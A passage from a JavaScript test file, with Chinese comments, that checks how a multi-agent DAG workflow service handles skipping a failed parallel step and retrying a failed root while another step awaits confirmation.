    // P1-2: DAG 中 Z(并行: 1 stop + 1 fail) -> Y(depends_on:[Z])，且兄弟根 R 并行运行；skipFailedAndContinue 必须恢复 run.status=running，待 R 完成后整链完成
    const stopDag = rt.workflowService.startRun({
      fromNode: "owner",
      actor: { kind: "owner", id: "owner" },
      title: "dag-skip-stop",
      goalText: "test skip stop",
      steps: [
        { key: "Z", name: "Step Z", mode: "parallel", default_agents: ["dag-a1", "dag-a2"], instruction: "check", depends_on: [] },
        { key: "Y", name: "Step Y", default_agents: ["dag-a3"], instruction: "after Z", depends_on: ["Z"] },
        { key: "R", name: "Step R", default_agents: ["dag-a3"], instruction: "sibling root", depends_on: [] },
      ],
    });
    const zTasks = stopDag.tasks.filter((t) => t.step_index === 0);
    const rTask = stopDag.tasks.find((t) => t.step_index === 2);
    const cz1 = await c1.claimTask(zTasks.find((t) => t.to_agent_id === "dag-a1").id);
    const cz2 = await c2.claimTask(zTasks.find((t) => t.to_agent_id === "dag-a2").id);
    await c1.complete(cz1.task.id, { summary: "stop here", text: "ok\n[A2A_FLOW: STOP]", claim_token: cz1.task.claim_token });
    await c2.fail(cz2.task.id, { error: "transient boom", retryable: false, claim_token: cz2.task.claim_token });
    assert.equal(rt.store.getWorkflowRun(stopDag.workflow_run.id).status, "paused_error");

    const afterSkip = rt.workflowService.skipFailedAndContinue(stopDag.workflow_run.id);
    assert.equal(afterSkip.workflow_run.status, "running", "Z 跳过并触发 stop 后，仍有兄弟根 R 在跑，run.status 必须恢复 running");
    assert.equal(afterSkip.workflow_run.step_states[0].status, "completed");
    assert.equal(afterSkip.workflow_run.step_states[1].status, "skipped");
    assert.equal(afterSkip.workflow_run.step_states[2].status, "running");

    const c3 = new GatewayClient(rt.url, { token: a3.token });
    const cr = await c3.claimTask(rTask.id);
    await c3.complete(cr.task.id, { summary: "R done", text: "R done", claim_token: cr.task.claim_token });
    assert.equal(rt.store.getWorkflowRun(stopDag.workflow_run.id).status, "completed", "兄弟根 R 完成后 DAG 应顺利收口 completed");

    // P1-3: DAG 中根 Z 失败，根 X (confirm_after) 完成等待确认；retryStep 后 run.status 应转为 waiting_confirm，允许确认 X 并待 Z 完成后整链收口
    const retryDag = rt.workflowService.startRun({
      fromNode: "owner",
      actor: { kind: "owner", id: "owner" },
      title: "dag-retry-confirm",
      goalText: "test retry with confirm",
      steps: [
        { key: "Z", name: "Root Z", default_agents: ["dag-a1"], instruction: "work Z", depends_on: [] },
        { key: "X", name: "Root X", default_agents: ["dag-a2"], instruction: "work X", confirm_after: true, depends_on: [] },
      ],
    });
    const rzTask = retryDag.tasks.find((t) => t.step_index === 0);
    const rxTask = retryDag.tasks.find((t) => t.step_index === 1);
    const crz = await c1.claimTask(rzTask.id);
    const crx = await c2.claimTask(rxTask.id);
    await c1.fail(crz.task.id, { error: "Z failed once", retryable: false, claim_token: crz.task.claim_token });
    await c2.complete(crx.task.id, { summary: "X ready", text: "X ready", claim_token: crx.task.claim_token });
    assert.equal(rt.store.getWorkflowRun(retryDag.workflow_run.id).status, "paused_error");

    const retried = rt.workflowService.retryStep(retryDag.workflow_run.id);
    assert.equal(retried.workflow_run.status, "waiting_confirm", "Z 重试恢复 running 后，因 X 正在 waiting_confirm，run.status 应精确推导为 waiting_confirm");
    assert.equal(retried.workflow_run.step_states[0].status, "running");
    assert.equal(retried.workflow_run.step_states[1].status, "waiting_confirm");

    // 确认 X（带显式 stepIndex 与 reviewRef）应成功（不再 409），然后完成重试后的 Z -> 整链 completed
    const refX = (await owner.getWorkflow(retryDag.workflow_run.id)).run.step_states[1].review_ref;
    assert.ok(typeof refX === "string" && refX.length > 0);
    const confirmed = rt.workflowService.confirmStep(retryDag.workflow_run.id, {
      stepIndex: 1,
      reviewRef: refX,
      note: "X approved",
    });
    assert.equal(confirmed.workflow_run.status, "running");
    const retriedZTask = retried.tasks[0];
    const crz2 = await c1.claimTask(retriedZTask.id);
    await c1.complete(crz2.task.id, { summary: "Z recovered", text: "Z recovered", claim_token: crz2.task.claim_token });
    assert.equal(rt.store.getWorkflowRun(retryDag.workflow_run.id).status, "completed");
  } finally {
    await rt.stop();
    fs.rmSync(dagDir, { recursive: true, force: true });
  }
});
